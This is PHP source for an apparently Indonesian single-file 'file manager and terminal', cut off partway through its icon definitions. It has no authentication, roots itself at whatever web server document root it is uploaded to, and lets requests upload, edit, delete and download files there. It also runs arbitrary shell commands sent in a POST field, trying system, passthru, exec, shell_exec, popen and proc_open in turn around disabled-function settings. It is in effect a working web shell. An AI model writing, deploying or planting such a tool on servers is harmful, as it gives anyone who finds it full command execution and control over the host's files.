<?php
/* ------------------------------------------------------------------
   Single-file file manager + terminal.
   Kompatibel PHP 5.2+ sampai PHP 8.x:
   - tanpa short array ([]), tanpa operator ??, tanpa short open tag
   - tanpa typed property / return type / arrow function
   - aman untuk display_errors On, magic quotes (PHP lama), dan
     short_open_tag Off
   Tanpa session & auth (pemakaian pribadi).
   Terminal memakai fungsi eksekusi PHP yang tersedia di host.
------------------------------------------------------------------- */

/* jangan pernah tampilkan warning/notice ke HTML atau header:
   host dengan display_errors=On bisa merusak redirect & response */
if (function_exists('ini_set')) @ini_set('display_errors', '0');
$fm_err = E_ALL & ~E_NOTICE;
if (defined('E_DEPRECATED')) $fm_err &= ~E_DEPRECATED;
if (function_exists('error_reporting')) @error_reporting($fm_err);

/* ---------- kompatibilitas input / escaping ---------- */

function fm_strip_slashes($value) {
    if (is_array($value)) {
        foreach ($value as $k => $v) $value[$k] = fm_strip_slashes($v);
        return $value;
    }

    return is_string($value) ? stripslashes($value) : $value;
}

/* magic quotes (PHP < 5.4) bikin path/nama file kena backslash */
if (function_exists('get_magic_quotes_gpc') && @get_magic_quotes_gpc()) {
    if (!empty($_GET))     $_GET     = fm_strip_slashes($_GET);
    if (!empty($_POST))    $_POST    = fm_strip_slashes($_POST);
    if (!empty($_COOKIE))  $_COOKIE  = fm_strip_slashes($_COOKIE);
    if (!empty($_REQUEST)) $_REQUEST = fm_strip_slashes($_REQUEST);
}

function fm_in($source, $key, $default = '') {
    if (!is_array($source) || !isset($source[$key])) return $default;

    $value = $source[$key];

    if (is_string($value) || is_int($value) || is_float($value)) {
        return str_replace("\0", '', (string)$value);
    }

    return $default;
}

function fm_get($key, $default = '') {
    return fm_in($_GET, $key, $default);
}

function fm_post($key, $default = '') {
    return fm_in($_POST, $key, $default);
}

function fm_h($value) {
    $flags = ENT_QUOTES;
    if (defined('ENT_SUBSTITUTE')) $flags |= ENT_SUBSTITUTE;

    $s = (string)$value;
    $out = htmlspecialchars($s, $flags, 'UTF-8');

    /* PHP lama tanpa ENT_SUBSTITUTE mengembalikan '' untuk byte non-UTF8 */
    if ($out === '' && $s !== '') {
        $out = htmlspecialchars($s, ENT_QUOTES);
    }

    return $out;
}

function fm_utf8_clean($value) {
    if (is_array($value)) {
        foreach ($value as $k => $v) $value[$k] = fm_utf8_clean($v);
        return $value;
    }

    if (!is_string($value) || $value === '') return $value;

    if (function_exists('mb_convert_encoding')) {
        if (function_exists('mb_check_encoding') && @mb_check_encoding($value, 'UTF-8')) return $value;
        $converted = @mb_convert_encoding($value, 'UTF-8', 'UTF-8');
        if (is_string($converted)) return $converted;
    }

    if (function_exists('iconv')) {
        $converted = @iconv('UTF-8', 'UTF-8//IGNORE', $value);
        if (is_string($converted)) return $converted === '' ? '?' : $converted;
    }

    return preg_replace('/[\x80-\xFF]/', '?', $value);
}

function fm_js($value) {
    $flags = 0;

    foreach (array('JSON_HEX_TAG', 'JSON_HEX_AMP', 'JSON_HEX_APOS', 'JSON_HEX_QUOT') as $constant) {
        if (defined($constant)) $flags |= constant($constant);
    }

    $json = $flags ? @json_encode($value, $flags) : @json_encode($value);

    if ($json === false) {
        $json = $flags ? @json_encode(fm_utf8_clean($value), $flags) : @json_encode(fm_utf8_clean($value));
        if ($json === false) return '""';
    }

    /* escape manual: aman juga di PHP lama yang belum punya JSON_HEX_* */
    return str_replace(
        array('<', '>', '&', "'"),
        array('\u003C', '\u003E', '\u0026', '\u0027'),
        $json
    );
}

function fm_status($code) {
    if (function_exists('http_response_code')) {
        @http_response_code($code);
        return;
    }

    $map = array(400 => 'Bad Request', 403 => 'Forbidden', 404 => 'Not Found', 503 => 'Service Unavailable');
    $text = isset($map[$code]) ? $map[$code] : 'Error';

    if (stripos(PHP_SAPI, 'cgi') !== false) {
        header('Status: ' . $code . ' ' . $text);
    } else {
        header('HTTP/1.1 ' . $code . ' ' . $text);
    }
}

function fm_php_ver() {
    if (defined('PHP_MAJOR_VERSION') && defined('PHP_MINOR_VERSION')) {
        return PHP_MAJOR_VERSION . '.' . PHP_MINOR_VERSION;
    }

    $parts = explode('.', PHP_VERSION);
    return $parts[0] . '.' . (isset($parts[1]) ? $parts[1] : '0');
}

function fm_mime($file, $name) {
    $mime = '';

    if (function_exists('mime_content_type')) {
        $mime = @mime_content_type($file);
    }

    if (!$mime) {
        $ext = strtolower(pathinfo((string)$name, PATHINFO_EXTENSION));
        $map = array(
            'png' => 'image/png', 'jpg' => 'image/jpeg', 'jpeg' => 'image/jpeg',
            'gif' => 'image/gif', 'webp' => 'image/webp', 'svg' => 'image/svg+xml',
            'bmp' => 'image/bmp', 'ico' => 'image/x-icon', 'avif' => 'image/avif',
            'mp4' => 'video/mp4', 'webm' => 'video/webm', 'mov' => 'video/quicktime',
            'm4v' => 'video/mp4',
            'mp3' => 'audio/mpeg', 'wav' => 'audio/wav', 'ogg' => 'audio/ogg',
            'm4a' => 'audio/mp4', 'flac' => 'audio/flac',
            'pdf' => 'application/pdf', 'zip' => 'application/zip',
            'txt' => 'text/plain', 'md' => 'text/plain', 'csv' => 'text/plain',
            'log' => 'text/plain', 'php' => 'text/plain', 'html' => 'text/html',
            'htm' => 'text/html', 'css' => 'text/css', 'js' => 'application/javascript',
            'json' => 'application/json', 'xml' => 'application/xml',
        );

        if (isset($map[$ext])) $mime = $map[$ext];
    }

    return $mime ? $mime : 'application/octet-stream';
}

/* ---------- path helpers ---------- */

function insideRoot($file, $root) {
    if ($file === false || $file === null || $file === '') return false;

    $file = str_replace('\\', '/', (string)$file);
    $root = rtrim(str_replace('\\', '/', (string)$root), '/');

    return $file === $root || strncmp($file, $root . '/', strlen($root) + 1) === 0;
}

function relPath($full, $root) {
    $full = str_replace('\\', '/', (string)$full);
    $root = rtrim(str_replace('\\', '/', (string)$root), '/');

    if ($full === $root) return '';
    if (strncmp($full, $root . '/', strlen($root) + 1) === 0) {
        return trim(substr($full, strlen($root)), '/');
    }

    return '';
}

/* nama item tunggal yang aman: tolak '.', '..', slash, NUL
   (backslash hanya ditolak di Windows karena di sana ia separator) */
function safeItem($name) {
    $name = (string)$name;
    if ($name === '' || $name === '.' || $name === '..') return '';
    if (strpos($name, '/') !== false || strpos($name, "\0") !== false) return '';
    if (DIRECTORY_SEPARATOR === '\\' && strpos($name, '\\') !== false) return '';

    return $name;
}

/* Root = document root web server, bukan folder tempat index.php berada.
   Jadi file ini bisa diupload di subfolder mana pun dan tetap menampilkan
   isi docroot. Fallback ke folder sendiri kalau DOCUMENT_ROOT tidak ada. */
$docroot = trim(fm_in($_SERVER, 'DOCUMENT_ROOT', ''));
$docrootReal = $docroot !== '' ? realpath($docroot) : false;
$isFsRoot = $docrootReal === '/' || ($docrootReal !== false && preg_match('#^[A-Za-z]:[\\\\/]?$#', $docrootReal));

if ($docrootReal !== false && !$isFsRoot && is_dir($docrootReal)) {
    $root = $docrootReal;
} else {
    $selfDir = dirname(__FILE__);
    $rootReal = realpath($selfDir);
    $root = $rootReal !== false ? $rootReal : $selfDir;
}

/* redirect tahan terhadap output yang sudah terlanjur dikirim host
   (mis. display_errors=On atau script yang disuntik server) */
function fm_redirect($url, $message = '') {
    if (!headers_sent()) {
        header('Location: ' . $url);
        exit;
    }

    echo '<!DOCTYPE html><html><head><meta charset="utf-8">'
        . '<meta http-equiv="refresh" content="0;url=' . fm_h($url) . '">'
        . '<script>location.replace(' . fm_js($url) . ');</script>'
        . '</head><body><a href="' . fm_h($url) . '">'
        . fm_h($message !== '' ? $message : 'Lanjutkan') . '</a></body></html>';
    exit;
}

function go($dir, $msg = '', $type = 'ok') {
    $url = '?' . ($dir !== '' ? 'dir=' . urlencode($dir) . '&' : '');
    if ($msg !== '') $url .= 'msg=' . urlencode($msg) . '&type=' . urlencode($type);
    fm_redirect($url, $msg);
}

function deletePath($target) {
    if (is_link($target) || is_file($target)) return @unlink($target);

    if (is_dir($target)) {
        $entries = @scandir($target);
        if (!is_array($entries)) return @rmdir($target);

        foreach ($entries as $entry) {
            if ($entry === '.' || $entry === '..') continue;
            deletePath($target . '/' . $entry);
        }
        return @rmdir($target);
    }

    return false;
}

function copyPath($src, $dst) {
    if (is_file($src)) return @copy($src, $dst);

    if (is_dir($src)) {
        if (!is_dir($dst) && !@mkdir($dst)) return false;

        $entries = @scandir($src);
        if (!is_array($entries)) return false;

        $ok = true;
        foreach ($entries as $entry) {
            if ($entry === '.' || $entry === '..') continue;
            $ok = copyPath($src . '/' . $entry, $dst . '/' . $entry) && $ok;
        }
        return $ok;
    }

    return false;
}

function uniqueName($dirPath, $name) {
    $target = $dirPath . '/' . $name;
    if (!file_exists($target)) return $target;

    $ext  = pathinfo($name, PATHINFO_EXTENSION);
    $base = pathinfo($name, PATHINFO_FILENAME);
    $suffix = $ext !== '' ? '.' . $ext : '';
    $i = 1;

    do {
        $candidate = $dirPath . '/' . $base . ' (' . $i . ')' . $suffix;
        $i++;
    } while (file_exists($candidate) && $i < 1000);

    return $candidate;
}

function uniqueDir($dirPath, $name) {
    $target = $dirPath . '/' . $name;
    if (!file_exists($target)) return $target;

    $i = 1;
    do {
        $candidate = $dirPath . '/' . $name . ' (' . $i . ')';
        $i++;
    } while (file_exists($candidate) && $i < 1000);

    return $candidate;
}

function addToZip($zip, $full, $local) {
    if (is_file($full)) {
        $zip->addFile($full, $local);
        return;
    }

    if (is_dir($full)) {
        $zip->addEmptyDir($local);
        $entries = @scandir($full);
        if (!is_array($entries)) return;

        foreach ($entries as $entry) {
            if ($entry === '.' || $entry === '..') continue;
            addToZip($zip, $full . '/' . $entry, $local . '/' . $entry);
        }
    }
}

function cleanItems($items) {
    $out = array();

    if (!is_array($items)) $items = $items === null ? array() : array($items);

    foreach ($items as $item) {
        if (!is_scalar($item)) continue;
        $name = safeItem(basename((string)$item));
        if ($name === '') continue;
        $out[$name] = $name;
    }

    return array_values($out);
}

function sortNames(&$list) {
    if (defined('SORT_NATURAL') && defined('SORT_FLAG_CASE')) {
        sort($list, SORT_NATURAL | SORT_FLAG_CASE);
    } else {
        usort($list, 'strnatcasecmp');
    }
}

$dir  = trim(str_replace('\\', '/', fm_get('dir')), '/');
$path = realpath($root . ($dir !== '' ? '/' . $dir : ''));

if ($path === false || !is_dir($path) || !insideRoot($path, $root)) {
    $dir  = '';
    $path = $root;
} else {
    $dir = relPath($path, $root);
}

$isTerm = isset($_GET['term']);

/* ---------------- terminal engine (single file) ----------------
   Urutan percobaan: system -> passthru -> exec -> shell_exec ->
   popen -> proc_open.
----------------------------------------------------------------- */

function term_fn_usable($fn) {
    if (!function_exists($fn)) return false;

    $disabled = array();

    if (function_exists('ini_get')) {
        $disabled = array_filter(array_map('trim', explode(',', (string)@ini_get('disable_functions'))));
    }

    return !in_array($fn, $disabled, true);
}

function term_functions() {
    return array('system', 'passthru', 'exec', 'shell_exec', 'popen', 'proc_open');
}

function term_token() {
    $hex = '';

    if (function_exists('random_bytes')) {
        try {
            $bytes = random_bytes(6);
            if (is_string($bytes)) $hex = bin2hex($bytes);
        } catch (Exception $e) {
            $hex = '';
        } catch (Throwable $e) {
            $hex = '';
        }
    }

    if ($hex === '' && function_exists('openssl_random_pseudo_bytes')) {
        $bytes = @openssl_random_pseudo_bytes(6);
        if (is_string($bytes) && strlen($bytes) === 6) $hex = bin2hex($bytes);
    }

    if ($hex === '') {
        $hex = substr(preg_replace('/[^a-f0-9]/i', '', md5(uniqid(mt_rand(), true))), 0, 12);
    }

    return 'FM' . $hex;
}

function term_stream_read($stream) {
    if (function_exists('stream_get_contents')) return (string)@stream_get_contents($stream);

    $out = '';
    while (!feof($stream)) {
        $chunk = @fread($stream, 8192);
        if ($chunk === false || $chunk === '') break;
        $out .= $chunk;
    }

    return $out;
}

/* jalankan satu fungsi eksekusi; return string output, atau null kalau gagal */
function term_call($fn, $cmd) {
    $level = ob_get_level();

    try {
        ob_start();

        if ($fn === 'system') {
            @system($cmd);
        } elseif ($fn === 'passthru') {
            @passthru($cmd);
        } elseif ($fn === 'exec') {
            $lines = array();
            @exec($cmd, $lines);
            echo implode(PHP_EOL, $lines);
        } elseif ($fn === 'shell_exec') {
            echo (string)@shell_exec($cmd);
        } elseif ($fn === 'popen') {
            $handle = @popen($cmd, 'r');
            if ($handle) {
                while (!feof($handle)) {
                    $chunk = @fread($handle, 8192);
                    if ($chunk === false) break;
                    echo $chunk;
                }
                pclose($handle);
            }
        } else {
            $desc = array(0 => array('pipe', 'r'), 1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
            $proc = @proc_open($cmd, $desc, $pipes);
            if (is_resource($proc)) {
                if (isset($pipes[0]) && is_resource($pipes[0])) fclose($pipes[0]);
                if (isset($pipes[1]) && is_resource($pipes[1])) {
                    echo term_stream_read($pipes[1]);
                    fclose($pipes[1]);
                }
                if (isset($pipes[2]) && is_resource($pipes[2])) {
                    echo term_stream_read($pipes[2]);
                    fclose($pipes[2]);
                }
                proc_close($proc);
            }
        }

        $out = ob_get_clean();

        return $out === false ? '' : $out;
    } catch (Exception $e) {
        while (ob_get_level() > $level) @ob_end_clean();
        return null;
    } catch (Throwable $e) {
        while (ob_get_level() > $level) @ob_end_clean();
        return null;
    }
}

/* cari fungsi yang benar-benar menghasilkan output. Hasil di-cache per request. */
function term_probe(&$log) {
    static $via = false;
    static $savedLog = null;

    $log = array();

    if (!is_array($savedLog)) $savedLog = array();

    if ($via !== false) {
        $log = $savedLog;
        return $via;
    }

    $token = term_token();
    $probes = array('echo ' . $token, 'printf ' . $token);

    foreach (term_functions() as $fn) {
        if (!term_fn_usable($fn)) {
            $log[] = $fn . ': disabled';
            continue;
        }

        $seen = '';
        foreach ($probes as $probe) {
            $out = term_call($fn, $probe . ' 2>&1');
            $seen = $out === null ? '' : trim($out);

            if ($seen !== '' && strpos($seen, $token) !== false) {
                $log[] = $fn . ': ok';
                $savedLog = $log;
                return $via = $fn;
            }
        }

        $log[] = $fn . ': ' . ($seen === '' ? 'no output' : $seen);
    }

    $savedLog = $log;
    return $via = null;
}

/* jalankan perintah; pilih fungsi yang sudah lolos probe, fallback ke rantai
   percobaan kalau probe tidak menemukan apa pun. */
function term_execute($cmd) {
    $log = array();
    $via = term_probe($log);

    /* probe sudah membuktikan tidak ada fungsi yang bisa jalan.
       Jangan eksekusi perintah berkali-kali (bisa duplikasi efek samping). */
    if ($via === null) return null;

    $out = term_call($via, $cmd . ' 2>&1');

    return $out === null ? null : array($out, $via);
}

/* jalankan perintah terminal */
if (isset($_POST['term_cmd'])) {
    if (function_exists('set_time_limit')) @set_time_limit(0);
    header('Content-Type: text/plain; charset=utf-8');
    header('Cache-Control: no-store');
    if (function_exists('ini_set')) @ini_set('display_errors', '0');

    $cmd = trim(fm_post('term_cmd'));

    if ($cmd === '') exit;

    if (function_exists('chdir')) @chdir($path);
    $result = term_execute($cmd);

    if ($result === null) {
        fm_status(503);
        exit("@@FMBEGIN@@\nHOST TIDAK DAPAT MENJALANKAN COMMAND APAPUN\n@@FMEND@@");
    }

    list($out, $via) = $result;
    header('X-Term-Via: ' . $via);
    echo "@@FMBEGIN@@\n" . $out . "\n@@FMEND@@";
    exit;
}

/* cek apakah host bisa menjalankan command (plain text, tahan output nyasar) */
if (isset($_GET['term_ping'])) {
    if (function_exists('set_time_limit')) @set_time_limit(0);
    header('Content-Type: text/plain; charset=utf-8');
    header('Cache-Control: no-store');
    if (function_exists('ini_set')) @ini_set('display_errors', '0');

    if (function_exists('chdir')) @chdir($path);

    $log = array();
    $via = term_probe($log);
    $ok  = $via !== null;

    header('X-Term-Ok: ' . ($ok ? '1' : '0'));

    $body  = ($ok ? 'OK' : 'FAIL') . ' via=' . ($via !== null && $via !== '' ? $via : '-') . "\n";
    $body .= 'php=' . PHP_VERSION . "\n";
    foreach ($log as $line) $body .= $line . "\n";

    echo "@@FMBEGIN@@\n" . $body . "@@FMEND@@";
    exit;
}

/* validasi "cd" per tab terminal (dipanggil via fetch) */
if (isset($_GET['term_cd'])) {
    $requested = trim(str_replace('\\', '/', fm_get('term_cd')));

    if ($requested === '' || $requested === '~' || $requested === '/') {
        $candidate = $root;
    } elseif (strpos($requested, '~/') === 0) {
        $candidate = realpath($root . '/' . substr($requested, 2));
    } else {
        $candidate = realpath($path . '/' . $requested);
    }

    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-store');

    if ($candidate !== false && insideRoot($candidate, $root) && is_dir($candidate)) {
        echo '@@FMBEGIN@@' . fm_js(array('ok' => true, 'dir' => relPath($candidate, $root))) . '@@FMEND@@';
    } else {
        echo '@@FMBEGIN@@' . fm_js(array('ok' => false)) . '@@FMEND@@';
    }

    exit;
}

/* POST kelewat besar (post_max_size) membuat $_POST/$_FILES kosong total di PHP */
if (isset($_SERVER['REQUEST_METHOD']) && $_SERVER['REQUEST_METHOD'] === 'POST'
    && empty($_POST) && empty($_FILES) && !empty($_SERVER['CONTENT_LENGTH'])) {
    go($dir, 'Request terlalu besar (melebihi post_max_size host)', 'error');
}

$previewExt = array('png','jpg','jpeg','gif','webp','svg','bmp','ico','avif','mp4','webm','mov','m4v','mp3','wav','ogg','m4a','flac','pdf');
$textExt    = array('php','phtml','js','mjs','ts','tsx','jsx','json','html','htm','css','scss','sass','less','md','txt','sql','py','sh','bash','zsh','yml','yaml','xml','ini','conf','env','log','csv','rb','go','rs','java','c','h','cpp','hpp','twig','blade','lock');

/* ---------------- ACTIONS ---------------- */

if (isset($_POST['upload'])) {
    $count = 0;
    $failed = 0;
    $tooBig = 0;
    $files = isset($_FILES['files']) && is_array($_FILES['files']) ? $_FILES['files'] : null;

    if ($files && isset($files['name'])) {
        if (!is_array($files['name'])) {
            $files = array(
                'name'     => array($files['name']),
                'type'     => array(isset($files['type']) ? $files['type'] : ''),
                'tmp_name' => array(isset($files['tmp_name']) ? $files['tmp_name'] : ''),
                'error'    => array(isset($files['error']) ? $files['error'] : UPLOAD_ERR_NO_FILE),
                'size'     => array(isset($files['size']) ? $files['size'] : 0),
            );
        }

        foreach ($files['name'] as $i => $name) {
            $error = isset($files['error'][$i]) ? $files['error'][$i] : UPLOAD_ERR_NO_FILE;
            $tmp   = isset($files['tmp_name'][$i]) && is_string($files['tmp_name'][$i]) ? $files['tmp_name'][$i] : '';
            $name  = is_scalar($name) ? safeItem(basename((string)$name)) : '';

            if ($error === UPLOAD_ERR_INI_SIZE || $error === UPLOAD_ERR_FORM_SIZE) $tooBig++;

            if ($error !== UPLOAD_ERR_OK || $name === '' || $tmp === '' || !is_uploaded_file($tmp)) {
                $failed++;
                continue;
            }

            if (move_uploaded_file($tmp, uniqueName($path, $name))) $count++;
            else $failed++;
        }
    }

    if ($count === 0 && $failed > 0) {
        if ($tooBig > 0) go($dir, 'Upload gagal: ukuran file melebihi batas host', 'error');
        go($dir, 'Upload gagal', 'error');
    }
    if ($count === 0) go($dir, 'Tidak ada file dipilih', 'error');

    $msg = $count . ' file diunggah' . ($failed ? ', ' . $failed . ' gagal' : '');
    if ($tooBig > 0) $msg .= ' (' . $tooBig . ' terlalu besar)';
    go($dir, $msg, $failed ? 'error' : 'ok');
}

if (isset($_POST['mkdir'])) {
    $name = safeItem(basename(trim(fm_post('folder'))));

    if ($name === '') go($dir, 'Nama folder kosong', 'error');
    if (file_exists($path . '/' . $name)) go($dir, 'Folder sudah ada', 'error');
    if (!@mkdir($path . '/' . $name)) go($dir, 'Gagal membuat folder', 'error');

    go($dir, 'Folder dibuat');
}

if (isset($_POST['mkfile'])) {
    $name = safeItem(basename(trim(fm_post('filename'))));

    if ($name === '') go($dir, 'Nama file kosong', 'error');
    if (file_exists($path . '/' . $name)) go($dir, 'File sudah ada', 'error');
    if (@file_put_contents($path . '/' . $name, '') === false) go($dir, 'Gagal membuat file', 'error');

    $url = '?' . ($dir !== '' ? 'dir=' . urlencode($dir) . '&' : '') . 'edit=' . urlencode($name) . '&msg=' . urlencode('File dibuat') . '&type=ok';
    fm_redirect($url, 'File dibuat');
}

if (isset($_POST['rename'])) {
    $old = safeItem(basename(fm_post('old')));
    $new = safeItem(basename(trim(fm_post('new'))));

    if ($old === '' || $new === '') go($dir, 'Nama tidak valid', 'error');
    if (!file_exists($path . '/' . $old)) go($dir, 'Item tidak ditemukan', 'error');
    if ($new === $old) go($dir);
    if (file_exists($path . '/' . $new)) go($dir, 'Nama sudah dipakai', 'error');
    if (!@rename($path . '/' . $old, $path . '/' . $new)) go($dir, 'Gagal rename', 'error');

    go($dir, 'Berhasil di-rename');
}

if (isset($_POST['delete'])) {
    $item = safeItem(basename(fm_post('file')));
    $target = $path . '/' . $item;

    if ($item === '' || $target === $root || (!file_exists($target) && !is_link($target))) {
        go($dir, 'Item tidak ditemukan', 'error');
    }

    if (!is_link($target)) {
        $realTarget = realpath($target);
        if ($realTarget === false || $realTarget === $root || !insideRoot($realTarget, $root)) {
            go($dir, 'Item tidak ditemukan', 'error');
        }
    }

    if (!deletePath($target)) go($dir, 'Gagal menghapus ' . $item, 'error');

    go($dir, 'Item dihapus');
}

if (isset($_POST['act'])) {
    $items  = cleanItems(isset($_POST['items']) ? $_POST['items'] : array());
    $act    = fm_post('act');
    $target = trim(str_replace('\\', '/', fm_post('target')), '/');

    if (!$items) go($dir, 'Tidak ada item terpilih', 'error');

    if ($act === 'delete') {
        $ok = 0;

        foreach ($items as $item) {
            $full = $path . '/' . $item;
            if ($full === $root || (!file_exists($full) && !is_link($full))) continue;

            if (!is_link($full)) {
                $realFull = realpath($full);
                if ($realFull === false || $realFull === $root || !insideRoot($realFull, $root)) continue;
            }

            if (deletePath($full)) $ok++;
        }

        go($dir, $ok . ' item dihapus');
    }

    if ($act === 'zip') {
        if (!class_exists('ZipArchive', false)) go($dir, 'Ekstensi zip tidak tersedia', 'error');

        $name = basename($target !== '' ? $target : 'archive.zip');
        if (!preg_match('/\.zip$/i', $name)) $name .= '.zip';

        $zipPath = $path . '/' . $name;
        if (file_exists($zipPath)) go($dir, 'File zip sudah ada', 'error');

        $zip = new ZipArchive();
        if ($zip->open($zipPath, ZipArchive::CREATE) !== true) go($dir, 'Gagal membuat zip', 'error');

        foreach ($items as $item) {
            $full = $path . '/' . $item;
            if (file_exists($full)) addToZip($zip, $full, $item);
        }

        $zip->close();
        go($dir, 'Zip dibuat: ' . $name);
    }

    if ($act === 'copy' || $act === 'move') {
        $dest = realpath($root . ($target !== '' ? '/' . $target : ''));

        if (!insideRoot($dest, $root) || !is_dir($dest)) go($dir, 'Folder tujuan tidak ada', 'error');
        if ($dest === $path) go($dir, 'Tujuan sama dengan folder ini', 'error');

        $ok = 0;
        $skip = 0;

        foreach ($items as $item) {
            $src = $path . '/' . $item;
            if (!file_exists($src)) continue;

            /* jangan menyalin folder ke dalam dirinya sendiri */
            $realSrc = realpath($src);
            if (is_dir($src) && $realSrc && strncmp($dest, $realSrc . '/', strlen($realSrc) + 1) === 0) {
                $skip++;
                continue;
            }

            $dst = $dest . '/' . $item;
            if (file_exists($dst)) {
                $skip++;
                continue;
            }

            if ($act === 'copy') {
                if (copyPath($src, $dst)) $ok++;
            } else {
                if (@rename($src, $dst)) $ok++;
                elseif (copyPath($src, $dst)) {
                    deletePath($src);
                    $ok++;
                }
            }
        }

        $label = $act === 'copy' ? 'disalin' : 'dipindah';
        go($dir, $ok . ' item ' . $label . ($skip ? ', ' . $skip . ' dilewati (sudah ada)' : ''));
    }

    go($dir, 'Aksi tidak dikenal', 'error');
}

if (isset($_POST['unzip'])) {
    if (!class_exists('ZipArchive', false)) go($dir, 'Ekstensi zip tidak tersedia', 'error');

    $file = realpath($path . '/' . basename(fm_post('unzip')));

    if (!insideRoot($file, $root) || !is_file($file)) go($dir, 'File zip tidak ditemukan', 'error');

    $zip = new ZipArchive();
    if ($zip->open($file) !== true) go($dir, 'Gagal membuka zip', 'error');

    /* tolak entri yang mencoba keluar folder tujuan */
    $safe = true;
    for ($i = 0; $i < $zip->numFiles; $i++) {
        $entry = str_replace('\\', '/', (string)$zip->getNameIndex($i));
        if ($entry === '' || $entry[0] === '/' || strpos($entry, '..') !== false
            || strpos($entry, "\0") !== false || preg_match('#^[A-Za-z]:#', $entry)) {
            $safe = false;
            break;
        }
    }

    if (!$safe) {
        $zip->close();
        go($dir, 'Zip berisi path tidak aman', 'error');
    }

    $base = preg_replace('/\.zip$/i', '', basename($file));
    $dest = uniqueDir($path, $base !== '' ? $base : 'extracted');
    @mkdir($dest);

    $ok = $zip->extractTo($dest);
    $zip->close();

    if (!$ok) {
        deletePath($dest);
        go($dir, 'Gagal extract zip', 'error');
    }

    go($dir, 'Diekstrak ke ' . basename($dest));
}

if (isset($_POST['save'])) {
    $item = safeItem(basename(fm_post('file')));
    $file = $item !== '' ? realpath($path . '/' . $item) : false;

    if ($file === false || !insideRoot($file, $root) || !is_file($file)) go($dir, 'File tidak ditemukan', 'error');
    if (@file_put_contents($file, fm_post('content')) === false) go($dir, 'Gagal menyimpan file', 'error');

    $url = '?' . ($dir !== '' ? 'dir=' . urlencode($dir) . '&' : '') . 'edit=' . urlencode(basename($file)) . '&msg=' . urlencode('Tersimpan') . '&type=ok';
    fm_redirect($url, 'Tersimpan');
}

if (isset($_GET['download']) || isset($_GET['raw'])) {
    $name = safeItem(basename(isset($_GET['download']) ? fm_get('download') : fm_get('raw')));
    $file = $name !== '' ? realpath($path . '/' . $name) : false;

    if ($file === false || !insideRoot($file, $root) || !is_file($file)) {
        fm_status(404);
        exit('Not found');
    }

    $mime = fm_mime($file, $name);

    header('Content-Type: ' . $mime);
    header('Content-Length: ' . filesize($file));
    header('Cache-Control: no-store');

    if (isset($_GET['download'])) {
        $safe = str_replace(array('"', "\r", "\n", '\\'), '', $name);
        header('Content-Disposition: attachment; filename="' . $safe . '"; filename*=UTF-8\'\'' . rawurlencode($name));
    } else {
        header('Content-Disposition: inline');
    }

    readfile($file);
    exit;
}

$editing = '';

if (isset($_GET['edit'])) {
    $editItem = safeItem(basename(fm_get('edit')));
    $candidate = $editItem !== '' ? realpath($path . '/' . $editItem) : false;
    if ($candidate !== false && insideRoot($candidate, $root) && is_file($candidate)) $editing = $candidate;
}

$isEditing = $editing !== '';

$items = @scandir($path);
if (!is_array($items)) $items = array();

$folders = array();
$files   = array();
$totalSize = 0;

foreach ($items as $item) {
    if ($item === '.' || $item === '..') continue;

    if (is_dir($path . '/' . $item)) {
        $folders[] = $item;
    } else {
        $files[] = $item;
        $totalSize += (int)@filesize($path . '/' . $item);
    }
}

sortNames($folders);
sortNames($files);

$totalFiles   = count($files);
$totalFolders = count($folders);

$breadcrumbs = array();
if ($dir !== '') {
    $current = '';

    foreach (explode('/', $dir) as $part) {
        if ($part === '') continue;
        $current .= ($current !== '' ? '/' : '') . $part;
        $breadcrumbs[] = array('name' => $part, 'path' => $current);
    }
}

$extensionColors = array(
    'php' => 'purple', 'phtml' => 'purple', 'js' => 'yellow', 'mjs' => 'yellow',
    'ts' => 'blue', 'tsx' => 'blue', 'jsx' => 'yellow',
    'html' => 'orange', 'htm' => 'orange', 'css' => 'blue', 'scss' => 'blue',
    'json' => 'yellow', 'py' => 'green', 'sql' => 'orange', 'md' => 'gray',
    'txt' => 'gray', 'pdf' => 'red', 'zip' => 'orange', 'rar' => 'orange',
    'png' => 'green', 'jpg' => 'green', 'jpeg' => 'green', 'gif' => 'green',
    'webp' => 'green', 'svg' => 'yellow', 'sh' => 'green', 'yml' => 'gray',
    'yaml' => 'gray', 'xml' => 'orange', 'mp4' => 'red', 'mp3' => 'blue',
);

function icon($name, $size = 18) {
    $icons = array(
        'folder' => '<path d="M3 7a2 2 0 0 1 2-2h5l2 2h7a2 2 0 0 1 2 2v9a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2z"/>',
        'file' => '<path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><path d="M14 2v6h6M8 13h8M8 17h8"/>',
        'upload' => '<path d="M12 16V4m-5 5 5-5 5 5M4 16v4h16v-4"/>',
        'plus' => '<path d="M12 5v14M5 12h14"/>',
        'edit' => '<path d="m16 4 4 4L9 19H5v-4z"/>',
        'trash' => '<path d="M3 6h18M8 6V4h8v2m3 0-1 14H6L5 6m4 4v6m6-6v6"/>',
        'rename' => '<path d="M4 7h16M4 12h10M4 17h16M17 10l3 2-3 2"/>',
        'search' => '<circle cx="11" cy="11" r="7"/><path d="m16 16 4 4"/>',
        'back' => '<path d="m15 18-6-6 6-6"/>',
        'home' => '<path d="m3 10 9-7 9 7v10a1 1 0 0 1-1 1h-6v-7h-4v7H4a1 1 0 0 1-1-1z"/>',
        'code' => '<path d="m8 17-5-5 5-5m8 10 5-5-5-5m-2-3-4 16"/>',
        'close' => '<path d="m18 6-12 12M6 6l12 12"/>',
        'download' => '<path d="M12 4v12m-5-5 5 5 5-5M4 20h16"/>',
        'zip' => '<path d="M21 8v13H3V8M1 3h22v5H1zM10 12h4"/>',
        'unzip' => '<path d="M21 8v13H3V8M1 3h22v5H1zM10 12h4"/><path d="m9 17 3-3 3 3"/>',
        'copy' => '<rect x="9" y="9" width="12" height="12" rx="2"/><path d="M5 15V5a2 2 0 0 1 2-2h10"/>',
        'move' => '<path d="M12 3v18M3 12h18m-6-6 3 3-3 3M6 6l3 3-3 3m0 6 3-3 3 3m6-6-3-3 3-3"/>',
        'grid' => '<rect x="3" y="3" width="7" height="7" rx="1"/><rect x="14" y="3" width="7" height="7" rx="1"/><rect x="3" y="14" width="7" height="7" rx="1"/><rect x="14" y="14" width="7" height="7" rx="1"/>',
        'list' => '<path d="M8 6h13M8 12h13M8 18h13M3 6h.01M3 12h.01M3 18h.01"/>',
        'eye' => '<path d="M2 12s3.5-7 10-7 10 7 10 7-3.5 7-10 7S2 12 2 12z"/><circle cx="12" cy="12" r="3"/>',
